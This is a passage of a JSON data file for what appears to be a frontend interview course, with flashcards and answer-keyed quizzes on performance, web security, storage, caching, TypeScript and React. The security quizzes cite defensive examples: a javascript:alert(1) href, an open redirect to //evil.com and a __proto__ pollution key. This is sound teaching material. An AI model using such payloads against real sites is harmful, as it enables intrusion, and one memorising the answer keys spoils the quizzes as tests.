ms","50 ms"],"a":1,"e":"1000 / 60 ≈ 16.7 ms for all work in a frame. 120 Hz screens halve it."},{"q":"Which collection is live and updates when the DOM changes?","o":["querySelectorAll result","getElementsByClassName result","Array.from(nodes)","[...el.children]"],"a":1,"e":"getElementsBy* and .children return live HTMLCollections. querySelectorAll returns a static NodeList."},{"q":"Best API to lazy-load images or trigger infinite scroll?","o":["scroll event + getBoundingClientRect","IntersectionObserver","MutationObserver","setInterval"],"a":1,"e":"It's asynchronous and doesn't force layout on every scroll."},{"q":"Which HTTP method is NOT idempotent?","o":["PUT","DELETE","POST","GET"],"a":2,"e":"Repeating a POST can create duplicates. Use idempotency keys for safe retries."},{"q":"Best transport for streaming LLM tokens from server to browser?","o":["Polling","Server-Sent Events or fetch streaming","WebRTC","localStorage"],"a":1,"e":"It's one-way streaming from server to client over plain HTTP."},{"q":"Why can import { debounce } from \"lodash\" bloat your bundle?","o":["It's slow","lodash is CommonJS and not tree-shakeable, so the whole library is included","debounce is large","It's deprecated"],"a":1,"e":"Use lodash-es or lodash/debounce."},{"q":"Which work belongs in a Web Worker?","o":["Updating the DOM","Parsing a 50MB CSV","Handling a click","Reading CSS variables"],"a":1,"e":"CPU-heavy, DOM-free work."},{"q":"What happens to an ArrayBuffer after it’s transferred to a worker?","o":["It’s copied","The sender can no longer use it","It’s shared","It’s serialised to JSON"],"a":1,"e":"Ownership moves to the receiver."}]},{"id":"security","n":5,"title":"Security","meta":"XSS, CSRF, CORS, CSP","lead":"The attacks a frontend can prevent or cause: script injection, forged requests, cross-origin rules, and the headers and storage choices that shut them down.","secs":[{"id":"sec-xss","k":"5.1","h":"Cross-site scripting (XSS)","viz":"xss","cards":[["XSS types","Stored, reflected, DOM-based"],["Dangerous sinks","innerHTML, document.write, eval, javascript: URLs"],["HTML sanitiser","DOMPurify"],["Lock down sinks","Trusted Types"]],"iq":[0,0,0,0,0,0]},{"id":"sec-csrf","k":"5.2","h":"CSRF and SameSite cookies","viz":"csrf","cards":[["Default SameSite in browsers","Lax"],["SameSite=None requires","Secure"],["Header to check against CSRF","Origin / Sec-Fetch-Site"],["CSRF token patterns","Synchroniser token, double-submit cookie"]],"iq":[0,0,0,0,0,0]},{"id":"sec-cors","k":"5.3","h":"Same-origin policy and CORS","viz":"cors","cards":[["Origin","scheme + host + port"],["Preflight method","OPTIONS"],["Credentials + wildcard origin?","Not allowed"],["Cache preflight results","Access-Control-Max-Age"]],"iq":[0,0,0,0,0,0]},{"id":"sec-csp","k":"5.4","h":"CSP and security headers","viz":"csp","cards":[["Strict CSP pieces","nonce + strict-dynamic + object-src none + base-uri none"],["Test CSP safely","Report-Only header"],["Force HTTPS header","Strict-Transport-Security"],["Anti-clickjacking","frame-ancestors"]],"iq":[0,0,0,0,0,0]},{"id":"sec-more","h":"More client-side attacks","k":"5.5","cards":[["Clickjacking defence","CSP frame-ancestors"],["Open redirect fix","Allow-list or relative paths only"],["Prototype pollution key","__proto__"],["postMessage receive check","event.origin"]],"iq":[0,0,0,0,0,0]},{"id":"sec-tls","h":"HTTPS, TLS and secure contexts","k":"5.6","cards":[["TLS guarantees","Confidentiality, integrity, authentication"],["HSTS preload","Built into browsers for first-visit protection"],["Check secure context","window.isSecureContext"],["Mixed content","HTTP subresources on an HTTPS page"]],"iq":[0,0,0,0,0,0]},{"id":"sec-3p","h":"Third-party code and iframes","k":"5.7","cards":[["SRI attribute","integrity=\"sha384-…\""],["Minimal iframe permissions","sandbox attribute"],["Heavy embed technique","Facade (load on interaction)"],["Third-party risk","Full DOM, cookie (non-httpOnly) and data access"]],"iq":[0,0,0,0,0,0]},{"id":"sec-auth","k":"5.8","h":"Tokens, auth and the supply chain","cards":[["SPA OAuth flow","Authorization Code + PKCE"],["Token storage preference","httpOnly, Secure, SameSite cookie"],["Refresh token safety","Rotation + reuse detection"],["Supply-chain basics","Lock files, npm ci, audits, reviews"]],"iq":[0,0,0,0,0,0]},{"id":"sec-privacy","h":"Data handling and privacy","k":"5.9","cards":[["India’s data protection law","DPDP Act"],["Strip PII from errors","Sentry beforeSend / scrubbing"],["Session replay default","Mask all inputs"],["Referrer leak protection","Referrer-Policy: strict-origin-when-cross-origin"]],"iq":[0,0,0,0,0,0]},{"id":"sec-checklist","h":"Frontend security checklist","k":"5.10","cards":[["Security model","Defence in depth"],["CI security checks","Audits, secret scanning, lint rules, SAST"],["Who enforces authorisation?","The server"],["Monitor XSS attempts","CSP violation reports"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"React escapes rendered strings. Which of these is still an XSS risk?","o":["{user.name} in JSX","<a href={user.website}> with user input","className={user.theme}","useState(user.bio)"],"a":1,"e":"An href of javascript:alert(1) runs code when clicked. Validate that the protocol is http or https."},{"q":"Which cookie attribute stops JavaScript from reading the cookie?","o":["Secure","SameSite=Strict","HttpOnly","Path=/"],"a":2,"e":"HttpOnly hides the cookie from document.cookie, so XSS can’t read it. The browser still sends it with requests."},{"q":"fetch with Content-Type: application/json to another origin will…","o":["be sent as a simple request","trigger an OPTIONS preflight first","always fail","skip CORS"],"a":1,"e":"application/json isn’t a safelisted content type, so the browser sends a preflight."},{"q":"A CORS response uses Access-Control-Allow-Origin: * and the request has credentials: include. Result?","o":["Works","The browser blocks reading the response","The server rejects it","Cookies are dropped silently but the response is readable"],"a":1,"e":"Credentialed requests need the exact origin echoed back, plus Allow-Credentials: true."},{"q":"Which header stops your site being framed for clickjacking?","o":["CSP frame-ancestors","HSTS","Referrer-Policy","nosniff"],"a":0,"e":"frame-ancestors (or the older X-Frame-Options) controls who can embed your page."},{"q":"app.example.com calls api.example.com. They are…","o":["same-origin and same-site","cross-origin but same-site","cross-site","same-origin, different site"],"a":1,"e":"The hosts differ, so it’s cross-origin. The registrable domain is the same, so it’s same-site and SameSite cookies are still sent."},{"q":"A login page redirects to ?next=//evil.com after sign-in. What is this?","o":["CSRF","Open redirect","XSS","Clickjacking"],"a":1,"e":"Allow only relative paths, or an allowlist of hosts. //evil.com is protocol-relative."},{"q":"Which iframe sandbox combination is dangerous for same-origin content?","o":["allow-forms + allow-popups","allow-scripts + allow-same-origin","allow-scripts alone","sandbox with nothing"],"a":1,"e":"Together they let the framed page reach into its parent and remove the sandbox."},{"q":"What does HSTS protect against?","o":["XSS","SSL stripping and downgrade to http","CSRF","SQL injection"],"a":1,"e":"The browser refuses plain http for the domain for max-age seconds."},{"q":"Where should a secret third-party API key live?","o":["A NEXT_PUBLIC_ env var","On your server, with the browser calling your backend","localStorage","An obfuscated JS file"],"a":1,"e":"Anything shipped to the browser is public, however it's obfuscated."},{"q":"A merge(target, JSON.parse(input)) lets an attacker add isAdmin to every object. Name?","o":["DOM clobbering","Prototype pollution","ReDoS","Tabnabbing"],"a":1,"e":"A __proto__ key in user JSON modifies Object.prototype."}]},{"id":"storage","n":6,"title":"Storage","meta":"Cookies, Web Storage, IndexedDB","lead":"Every place a browser can keep data, what each costs, who can read it, and how long it survives.","secs":[{"id":"st-overview","k":"6.1","h":"The storage map","viz":"storechooser","cards":[["localStorage size","~5MB, synchronous strings"],["Worker-available storage","IndexedDB, Cache API"],["Check quota","navigator.storage.estimate()"],["Request persistence","navigator.storage.persist()"]],"iq":[0,0,0,0,0,0]},{"id":"st-cookies","k":"6.2","h":"Cookies in depth","viz":"cookie","cards":[["Session cookie flags","HttpOnly; Secure; SameSite"],["Host-locked cookie prefix","__Host-"],["Per-site embed cookies","Partitioned (CHIPS)"],["Host-only cookie","Omit the Domain attribute"]],"iq":[0,0,0,0,0,0]},{"id":"st-web","k":"6.3","h":"localStorage and sessionStorage","cards":[["Web Storage value type","Strings only"],["Cross-tab change event","storage"],["sessionStorage scope","Per tab"],["Good uses","Theme, UI preferences, drafts (non-sensitive)"]],"iq":[0,0,0,0,0,0]},{"id":"st-idb","k":"6.4","h":"IndexedDB, Cache API, quotas","cards":[["IndexedDB structure","Databases, object stores, indexes, transactions"],["Schema change hook","onupgradeneeded"],["Promise wrapper","idb (or Dexie)"],["HTTP response storage","Cache API"]],"iq":[0,0,0,0,0,0]},{"id":"st-privacy","h":"Partitioning, third-party cookies and privacy","k":"6.5","cards":[["Storage partition key","Embedded origin + top-level site"],["Embed cookie access","Storage Access API"],["Federated login API","FedCM"],["Per-site embed cookie","Partitioned attribute"]],"iq":[0,0,0,0,0,0]},{"id":"st-offline","h":"Offline-first and sync patterns","k":"6.6","cards":[["Offline write queue","Outbox in IndexedDB"],["Safe retries","Idempotency keys"],["Auto-merging data structures","CRDTs (Yjs, Automerge)"],["Deferred SW task API","Background Sync"]],"iq":[0,0,0,0,0,0]},{"id":"st-where","h":"Where state should live","k":"6.7","cards":[["Shareable view state","URL"],["Session identifier","httpOnly cookie"],["Drafts that survive reloads","IndexedDB or localStorage"],["Server data","Query cache or RSC"]],"iq":[0,0,0,0,0]},{"id":"st-live","h":"Try the real storage APIs","viz":"livestore","k":"6.8","cards":[["Inspect storage","DevTools → Application"],["Wipe origin data header","Clear-Site-Data"],["Quota check","navigator.storage.estimate()"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Which storage is sent to the server automatically on every matching request?","o":["localStorage","Cookies","IndexedDB","sessionStorage"],"a":1,"e":"Only cookies are attached to requests automatically."},{"q":"A user opens your app in a new tab. What does sessionStorage contain there?","o":["A copy of the other tab","Nothing, it starts empty","The same live object","Whatever localStorage has"],"a":1,"e":"sessionStorage is per tab. Only duplicating a tab copies it."},{"q":"You need to store 50 MB of offline records with indexes. Best choice?","o":["localStorage","Cookies","IndexedDB","sessionStorage"],"a":2,"e":"IndexedDB is asynchronous, structured, indexed and limited only by the shared disk quota."},{"q":"Which cookie prefix forces Secure, Path=/ and no Domain attribute?","o":["__Secure-","__Host-","__Same-","__Http-"],"a":1,"e":"__Host- locks the cookie to the exact host over HTTPS."},{"q":"Why does reading localStorage in a component body cause a Next.js hydration warning?","o":["localStorage is async","The server renders without it, so the first client render produces different output","React forbids it","It is too slow"],"a":1,"e":"The server HTML was rendered without that value. Read it in an effect or with useSyncExternalStore and a server snapshot."},{"q":"How do you sync logout across open tabs of the same origin?","o":["A cookie with SameSite","The storage event or BroadcastChannel","sessionStorage","A service worker cache"],"a":1,"e":"Both notify other tabs of the same origin when something changes."},{"q":"Which state belongs in the URL?","o":["Auth token","Search filters and current page","Hover state","Unsaved password"],"a":1,"e":"It's shareable and bookmarkable, and back and forward navigation work."},{"q":"In Safari, a cookie set with document.cookie and a 1-year expiry lasts…","o":["1 year","At most 7 days (ITP cap)","Until the tab closes","24 hours"],"a":1,"e":"Set long-lived cookies from the server with Set-Cookie."},{"q":"navigator.onLine === true guarantees…","o":["The API is reachable","Only that a network interface is connected","Fast internet","The service worker is active"],"a":1,"e":"Treat failed requests as the real offline signal."},{"q":"What does the Partitioned cookie attribute (CHIPS) do?","o":["Encrypts the cookie","Gives a third-party embed a separate cookie jar per top-level site","Splits large cookies","Shares cookies across subdomains"],"a":1,"e":"Embeds keep state per site without enabling cross-site tracking."}]},{"id":"caching","n":7,"title":"Caching","meta":"HTTP cache, CDN, SW, app cache","lead":"Where responses get cached between your server and the screen, the headers that control each layer, and the strategies for assets, HTML, APIs and offline use.","secs":[{"id":"ca-layers","k":"7.1","h":"The cache layers","viz":"layers","cards":[["Instant back navigation","bfcache"],["bfcache-safe alternative to unload","pagehide"],["Closest cache to the user","Memory cache"],["Edge cache","CDN"]],"iq":[0,0,0,0,0]},{"id":"ca-http","k":"7.2","h":"HTTP caching headers","viz":"httpcache","cards":[["Revalidate every time","Cache-Control: no-cache"],["Never store","Cache-Control: no-store"],["Shared cache lifetime","s-maxage"],["Validator headers","ETag / Last-Modified"]],"iq":[0,0,0,0,0,0]},{"id":"ca-strategy","k":"7.3","h":"A production caching recipe","cards":[["Hashed asset policy","public, max-age=31536000, immutable"],["HTML policy","no-cache (revalidate) or short + purge"],["After deploy","Keep old assets; reload on chunk errors"],["SW script caching","Short / no-cache"]],"iq":[0,0,0,0,0]},{"id":"ca-cdn","h":"CDNs in depth","k":"7.4","cards":[["CDN hit vs miss","Served from edge vs fetched from origin"],["Precise invalidation","Surrogate keys / cache tags"],["Stampede protection","Origin shield / request collapsing"],["Never cache publicly","Responses with Set-Cookie or user data"]],"iq":[0,0,0,0,0,0]},{"id":"ca-hints","h":"Prefetching and speculative loading","k":"7.5","cards":[["Current-page critical resource","preload"],["Next-navigation resource","prefetch"],["Early connection","preconnect"],["Instant next page","Speculation Rules prerender"]],"iq":[0,0,0,0,0,0]},{"id":"ca-sw","k":"7.6","h":"Service worker strategies","viz":"swstrat","cards":[["SW lifecycle","Install, waiting, activate, fetch"],["Hashed asset strategy","Cache first"],["HTML strategy","Network first"],["SW toolkit","Workbox"]],"iq":[0,0,0,0,0,0]},{"id":"ca-app","k":"7.7","h":"Application-level caching","viz":"rq","cards":[["Freshness option","staleTime"],["Unused data lifetime","gcTime"],["Key design","Hierarchical arrays with all params"],["After mutation","invalidateQueries / setQueryData"]],"iq":[0,0,0,0,0]},{"id":"ca-next","h":"Caching in the Next.js App Router","k":"7.8","cards":[["Opt a fetch into caching","cache: \"force-cache\" / next.revalidate"],["Function-level cache directive","\"use cache\""],["Client refresh","router.refresh()"],["Deep dive","Module 10: Caching and revalidation"]],"iq":[0,0,0,0,0]},{"id":"ca-memo","h":"Invalidation strategies and LRU caches","viz":"lru","k":"7.9","cards":[["LRU data structure in JS","Map (ordered)"],["Dedupe concurrent requests","Cache the promise"],["Invalidation strategies","TTL, events/tags, versioned keys, SWR"],["Memory-safe memo by object","WeakMap"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ca-pwa","h":"Progressive Web Apps","cards":[["Icon sizes a manifest should have","192 and 512 pixels, plus a maskable one"],["Update without surprises","Show a message, then <code>skipWaiting</code> and reload"],["Web push on iOS needs…","The app added to the home screen (16.4 or later)"],["<code>navigator.onLine</code> is true means…","There's a network, not necessarily internet"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does Cache-Control: no-cache mean?","o":["Never store the response","Store it, but revalidate with the server before each use","Cache only in memory","Cache for 0 seconds then delete"],"a":1,"e":"no-store means never store. no-cache means always check first, usually getting a cheap 304."},{"q":"Best header for main.3f9a1c.js (content-hashed)?","o":["no-cache","max-age=60","public, max-age=31536000, immutable","no-store"],"a":2,"e":"Its URL changes whenever its content changes, so it can be cached forever."},{"q":"The browser sends If-None-Match and the resource is unchanged. The server responds…","o":["200 with the full body","304 Not Modified without a body","204 No Content","412 Precondition Failed"],"a":1,"e":"304 tells the browser to reuse its cached body and treat it as fresh again."},{"q":"In TanStack Query, data is shown instantly from cache but refetched in the background on mount. Which setting makes it skip that refetch for 5 minutes?","o":["gcTime: 300000","staleTime: 300000","retry: 5","refetchInterval: 300000"],"a":1,"e":"staleTime controls freshness. gcTime only controls how long unused data stays in memory."},{"q":"Which service worker strategy fits a news feed that should show something instantly and update soon after?","o":["Cache only","Network only","Stale-while-revalidate","Cache first, never update"],"a":2,"e":"Serve the cached copy now and fetch a fresh one for the next view."},{"q":"After a deploy, some users get ChunkLoadError. Most likely cause?","o":["The CDN is down","The old HTML is cached and references chunk files that no longer exist","A service worker is missing","Too many requests"],"a":1,"e":"The HTML must revalidate (no-cache). Keep old chunks around for a while, or reload once on this error."},{"q":"Which hint renders the entire next page in advance?","o":["preconnect","prefetch","Speculation Rules prerender","dns-prefetch"],"a":2,"e":"prefetch only downloads resources; prerender fully renders the page so navigation is instant."},{"q":"A response with Set-Cookie and user data gets cached by the CDN. Risk?","o":["None","Other users may receive that user's data and session","Slower responses","Higher bills only"],"a":1,"e":"Mark personalised responses private or no-store, and keep them out of shared caches."},{"q":"In an LRU cache with capacity 2: put(a), put(b), get(a), put(c). Which key is evicted?","o":["a","b","c","none"],"a":1,"e":"get(a) made a the most recent, so b was least recently used."},{"q":"In Next.js 15+, a plain fetch() inside a Server Component is…","o":["Cached forever by default","Not cached by default; opt in with force-cache, revalidate or \"use cache\"","Cached for 60 seconds","Only cached in development"],"a":1,"e":"Next 15 flipped the default to uncached."},{"q":"stale-if-error is useful because…","o":["It speeds up every request","It serves cached content when the origin fails","It prevents XSS","It compresses responses"],"a":1,"e":"A cheap resilience win during outages."}]},{"n":8,"secs":[{"k":"","id":"ts-why","h":"What TypeScript does (and doesn't do)","cards":[["Types at runtime","Erased. Only enums, classes and similar constructs emit code."],["Structural typing","Compatibility depends on shape, not on name."],["Type-check without emitting files","<code>tsc --noEmit</code>"],["<code>as User</code> on API data","No runtime check. It only silences the compiler."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-basics","h":"Everyday types, any, unknown and never","cards":[["any vs unknown","any turns checking off. unknown makes you narrow first."],["string &amp; number","never"],["Literal types from an object","<code>as const</code>"],["Union of an object's values","<code>typeof O[keyof typeof O]</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-objects","h":"Interfaces, type aliases and object types","cards":[["Only interfaces can…","Merge declarations"],["Only type aliases can…","Name unions, tuples, mapped and conditional types"],["Excess property check applies to…","Fresh object literals"],["<code>Object.keys(o)</code> returns","<code>string[]</code>, because the object may have extra keys"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-narrowing","h":"Narrowing and discriminated unions","cards":[["Exhaustive check","<code>const x: never = value</code> in the default branch"],["Type predicate syntax","<code>x is User</code>"],["Assertion function syntax","<code>asserts x is User</code>"],["Better than loading/error/data flags","A discriminated union on <code>status</code>"]],"viz":"narrowing","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ts-functions","h":"Typing functions, overloads and callbacks","cards":[["Function parameters are…","Contravariant"],["Function return types are…","Covariant"],["void callback type means…","The return value will be ignored"],["Callers of an overloaded function see…","Only the overload signatures"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ts-generics","h":"Generics and constraints","cards":[["Type-safe property getter","<code>&lt;T, K extends keyof T&gt;(o: T, k: K) =&gt; T[K]</code>"],["Generic arrow function in .tsx","<code>&lt;T,&gt;(x: T) =&gt; x</code>"],["Keep literals when inferring","<code>&lt;const T&gt;</code>"],["A generic used only in the return type","A cast in disguise"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-mapped","h":"keyof, typeof, indexed access and mapped types","cards":[["Partial, implemented","<code>{ [K in keyof T]?: T[K] }</code>"],["Union from a const array","<code>(typeof ARR)[number]</code>"],["Remove readonly","<code>-readonly [K in keyof T]</code>"],["Filter keys in a mapped type","<code>as Condition ? K : never</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-conditional","h":"Conditional types, infer and template literals","cards":[["ReturnType, implemented","<code>F extends (...a: any[]) =&gt; infer R ? R : never</code>"],["Exclude, implemented","<code>T extends U ? never : T</code>"],["Stop distribution","<code>[T] extends [U]</code>"],["Test for never","<code>[T] extends [never]</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-utility","h":"Utility types and typical type challenges","cards":[["Omit, implemented","<code>Pick&lt;T, Exclude&lt;keyof T, K&gt;&gt;</code>"],["Type of an async function's resolved value","<code>Awaited&lt;ReturnType&lt;typeof fn&gt;&gt;</code>"],["Make a prop forbidden","<code>prop?: never</code>"],["Make some keys optional","<code>Omit&lt;T, K&gt; &amp; Partial&lt;Pick&lt;T, K&gt;&gt;</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-boundaries","h":"Safe boundaries: validation, satisfies and branded types","cards":[["Type from a zod schema","<code>z.infer&lt;typeof Schema&gt;</code>"],["Check a value but keep its precise type","<code>satisfies</code>"],["Stop UserId and OrderId mixing","Branded types"],["Type of e in catch (strict)","<code>unknown</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ts-config","h":"tsconfig, strict mode and declaration files","cards":[["Most valuable flag outside strict","<code>noUncheckedIndexedAccess</code>"],["Resolution mode for Vite apps","<code>\"moduleResolution\": \"bundler\"</code>"],["Type an untyped package","<code>declare module 'name' { … }</code>"],["paths aliases also need…","Matching bundler and test runner config"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ts-practice","h":"TypeScript interview practice","cards":[["Type for a timer id","<code>ReturnType&lt;typeof setTimeout&gt;</code>"],["Preserve parameters in a wrapper","<code>&lt;A extends unknown[]&gt;(fn: (...a: A) =&gt; void)</code>"],["Typed emitter key idea","<code>K extends keyof Events</code>, payload <code>Events[K]</code>"],["Order of tools","Annotation, union, generic, conditional"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"JSON.parse returns any. What's the safest way to handle its result?","o":["Cast it with as","Treat it as unknown and validate it","Use a non-null assertion","Leave it as any"],"a":1,"e":"Validation is the only step that checks the real data."},{"q":"Which declaration can be merged by declaring it twice?","o":["type","interface","const","enum member"],"a":1,"e":"Interfaces with the same name in one scope merge."},{"q":"A switch assigns the value to never in its default branch. Why?","o":["To make it faster","To get a compile error when a new case isn't handled","To catch runtime errors","To satisfy ESLint"],"a":1,"e":"An unhandled member isn't assignable to never."},{"q":"What is keyof { a: string; b: number }?","o":["string | number","'a' | 'b'","['a', 'b']","string"],"a":1,"e":"keyof gives a union of the property names."},{"q":"Which type is inferred for x in: const x = { role: 'admin' }?","o":["{ role: 'admin' }","{ role: string }","{ readonly role: 'admin' }","any"],"a":1,"e":"Property literals widen unless you add as const."},{"q":"Exclude<'a' | 'b' | never, 'a'> is…","o":["'a'","'b'","never","'b' | never"],"a":1,"e":"'a' is removed, and never disappears from any union."},{"q":"Which operator checks a config object and keeps its literal types?","o":["as","!","satisfies","extends"],"a":2,"e":"satisfies validates without widening."},{"q":"What does isolatedModules protect you from?","o":["Circular imports","Code that can't be transpiled one file at a time","Duplicate types","Slow builds"],"a":1,"e":"Vite, SWC and Babel see only one file at a time."},{"q":"A function type with fewer parameters than expected is…","o":["An error","Assignable","Assignable only with any","A runtime error"],"a":1,"e":"Extra arguments are ignored."},{"q":"Which is a real runtime check?","o":["value as User","value satisfies User","value instanceof Date","const v: User = value"],"a":2,"e":"Only instanceof survives compilation."}],"id":"typescript","title":"TypeScript","meta":"Narrowing, generics, utility types, tsconfig","lead":"TypeScript from everyday types to interview-level type problems: narrowing and discriminated unions, generics, mapped and conditional types, safe boundaries, compiler settings and practice questions."},{"id":"react","n":9,"title":"React","meta":"Hooks, Fiber, performance, patterns, React 19","lead":"React in interview depth: the component model, render and commit, every hook and effect, refs and context, Fiber and the scheduler, performance and the Compiler, patterns and state management, concurrent features and React 19, server rendering, testing, TypeScript, accessibility, security and the machine coding round.","secs":[{"id":"re-jsx","h":"JSX and the component model","k":"8.1","cards":[["JSX compiles to…","jsx(type, props) calls returning element objects"],["Props vs state","Props: inputs, read-only. State: owned, changed via setter."],["Lifting state up","Move shared state to the closest common parent."],["Danger of {count && …}","Renders 0 when count is 0."]],"iq":[0,0,0,0,0,0,0]},{"id":"re-phases","k":"8.2","h":"Render and commit","viz":"phases","cards":[["React update phases","Trigger, render, commit, passive effects."],["Which phase must be pure?","Render"],["useLayoutEffect timing","After DOM mutation, before paint."],["Strict Mode double render","Development only, to catch impure code."]],"iq":[0,0,0,0,0,0]},{"id":"re-state","h":"State updates and batching","viz":"batching","k":"8.3","cards":[["State is a…","Snapshot per render"],["Updater function form","setX(prev => next)"],["React 18 batching","Batches updates from all sources, not only events."],["Force sync update","flushSync(() => setX(v))"]],"iq":[0,0,0,0,0,0],"play":1},{"id":"re-keys","k":"8.4","h":"Reconciliation and keys","viz":"keys","cards":[["Lists are matched by…","key"],["Index key is OK when…","The list is static and items are stateless."],["Type change at a position","Destroys and remounts the subtree."],["Reset state from parent","Change its key."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"re-rerender","k":"8.5","h":"Why components re-render","viz":"rerender","cards":[["Three re-render triggers","State, parent render, context."],["React.memo compares…","Props with Object.is, shallowly."],["Lift content up","Pass expensive subtrees as children so they keep their reference."],["Context re-render fix","Memoise value, split contexts, or use selectors."]],"iq":[0,0,0,0,0,0,0],"play":1},{"id":"re-perf","h":"React performance toolkit","k":"8.6","cards":[["Profiling tool","React DevTools Profiler (+ Chrome Performance)"],["Optimise in this order","Measure, restructure, memoise, virtualise, split."],["React Compiler","Automatic memoisation at build time."],["Heavy update, keep typing smooth","startTransition / useDeferredValue"]],"iq":[0,0,0,0,0,0]},{"id":"re-hooks","k":"8.7","h":"Hooks under the hood","viz":"effects","cards":[["Rules of hooks","Top level only; only in components or custom hooks."],["Why call order matters","Hooks are matched by position in a list."],["Stale closure fixes","Deps, updater functions, refs, useEffectEvent."],["Hook-like API usable conditionally","use()"]],"iq":[0,0,0,0,0,0]},{"id":"re-morehooks","h":"Hooks reference","k":"8.8","cards":[["useReducer is best for…","Related state with defined transitions."],["useSyncExternalStore args","subscribe, getSnapshot, getServerSnapshot"],["useId is for…","SSR-safe ids for labels and ARIA."],["useRef changes trigger render?","No"]],"iq":[0,0,0,0,0,0]},{"id":"re-patterns","h":"Component patterns","k":"8.9","cards":[["Compound component state sharing","Context plus a guarded custom hook."],["Controlled props","value + onChange"],["Headless library examples","Radix, React Aria, TanStack Table, Downshift"],["asChild / Slot","Merges behaviour onto the child element you pass."]],"iq":[0,0,0,0,0,0]},{"id":"re-concurrent","k":"8.10","h":"Concurrent React and Suspense","cards":[["useTransition returns","[isPending, startTransition]"],["useDeferredValue","A lagging copy of a value for expensive children."],["What can suspend?","lazy() code, use(promise), Suspense-enabled data libraries."],["Transitions help which metric?","INP"]],"iq":[0,0,0,0,0,0]},{"id":"re-errors","h":"Error boundaries","k":"8.11","cards":[["Boundaries catch errors in…","Render, lifecycles, constructors below them."],["Not caught by boundaries","Handlers, async code, SSR, the boundary itself."],["Popular library","react-error-boundary"],["Reset a boundary when data changes","resetKeys"]],"iq":[0,0,0,0,0,0]},{"id":"re-forms","h":"Forms in React","k":"8.12","cards":[["Controlled input props","value + onChange"],["Uncontrolled input","defaultValue; read via ref or FormData."],["Popular form stack","React Hook Form + zod"],["React 19 form hooks","useActionState, useFormStatus, useOptimistic"]],"iq":[0,0,0,0,0,0]},{"id":"re-data","h":"Data fetching patterns","k":"8.13","cards":[["Server state vs client state","Server state is a cache of remote data."],["TanStack Query freshness option","staleTime"],["Prevent fetch race conditions","AbortController or an ignore flag in cleanup."],["After a mutation","Invalidate or update related queries."]],"iq":[0,0,0,0,0,0]},{"id":"re-rsc","k":"8.14","h":"SSR, hydration and Server Components","viz":"rsc","cards":[["Hydration","Attaching React to server-rendered HTML."],["Common mismatch causes","Dates, random values, window checks, invalid nesting."],["RSC vs SSR","RSC: server-only, no JS. SSR: HTML first, then hydrate."],["Selective hydration","Boundaries hydrate independently, by priority."]],"iq":[0,0,0,0,0,0]},{"id":"re-next","h":"Next.js App Router essentials","k":"8.15","cards":[["loading.tsx is…","A Suspense fallback."],["error.tsx is…","An error boundary (client component)."],["Persistent wrapper file","layout.tsx"],["Deep dive","Module 10: Next.js"]],"iq":[0,0,0,0,0]},{"id":"re-statemgmt","h":"State management libraries","k":"8.16","cards":[["Server data belongs in…","A query cache (TanStack Query, RTK Query) or RSC."],["Lightweight store with selectors","Zustand"],["Derived data in Redux","Memoised selectors (createSelector)"],["Shareable filters","URL search params"]],"iq":[0,0,0,0,0,0]},{"id":"re-testing","h":"Testing React applications","k":"8.17","cards":[["Testing Library principle","Test what users see and do."],["Network mocking tool","MSW (Mock Service Worker)"],["Async query","findBy (returns a promise)"],["Testing hooks","renderHook"]],"iq":[0,0,0,0,0,0,0]},{"id":"re-ts","h":"TypeScript with React","k":"8.18","cards":[["Native button props type","React.ComponentPropsWithoutRef<\"button\">"],["Children type","React.ReactNode"],["Infer a type from a zod schema","<code>z.infer&lt;typeof Schema&gt;</code>"],["Check without widening","satisfies"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-effects","h":"Effects in depth (and when you don’t need one)","cards":[["Purpose of an effect","Synchronise with an external system."],["Reset state on prop change","Use a key, not an effect."],["Non-reactive logic in effects","useEffectEvent"],["Effect runs twice in dev","Strict Mode checking your cleanup."]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-refs","h":"Refs, DOM access and portals","cards":[["ref.current changes trigger render?","No"],["forwardRef in React 19","Not needed: ref is a prop."],["Portal events bubble through…","The React tree"],["React 19 callback ref feature","Can return a cleanup function."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-context","h":"Context in depth","cards":[["Context re-render rule","All consumers re-render when the value changes identity."],["Context performance fixes","Memoise, split, keep fast state out."],["React 19 provider syntax","<code>&lt;Ctx value={v}&gt;</code> instead of <code>&lt;Ctx.Provider&gt;</code>"],["Read context conditionally","use(Ctx)"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-customhooks","h":"Designing custom hooks","cards":[["Custom hooks share…","Logic, not state."],["Tuple vs object return","Tuple for 2 renamable values; object for more."],["Latest-callback pattern","Store the callback in a ref (or useEffectEvent)."],["Test a hook","renderHook from Testing Library."]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-fiber","h":"Fiber, the reconciler and the scheduler","viz":"fiberwalk","cards":[["Fiber tree links","child, sibling, return"],["Double buffering","Current tree + work-in-progress tree, swapped on commit."],["Scheduler time slice","About 5ms, then yield to the browser."],["Commit sub-phases","Before mutation, mutation, layout."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-react19","h":"React 19 and the React Compiler","cards":[["useOptimistic","Temporary UI during an action that reverts on failure."],["use(promise)","Suspends until the promise resolves."],["Activity component","Hide UI while keeping its state (19.2)."],["Removed in React 19","ReactDOM.render, string refs, propTypes/defaultProps for functions."]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"re-a11y","h":"Accessibility in React","cards":[["Accessible button","Use <code>&lt;button&gt;</code>, not div onClick."],["SSR-safe label id","useId()"],["Announce async updates","aria-live=\"polite\" region"],["A11y lint 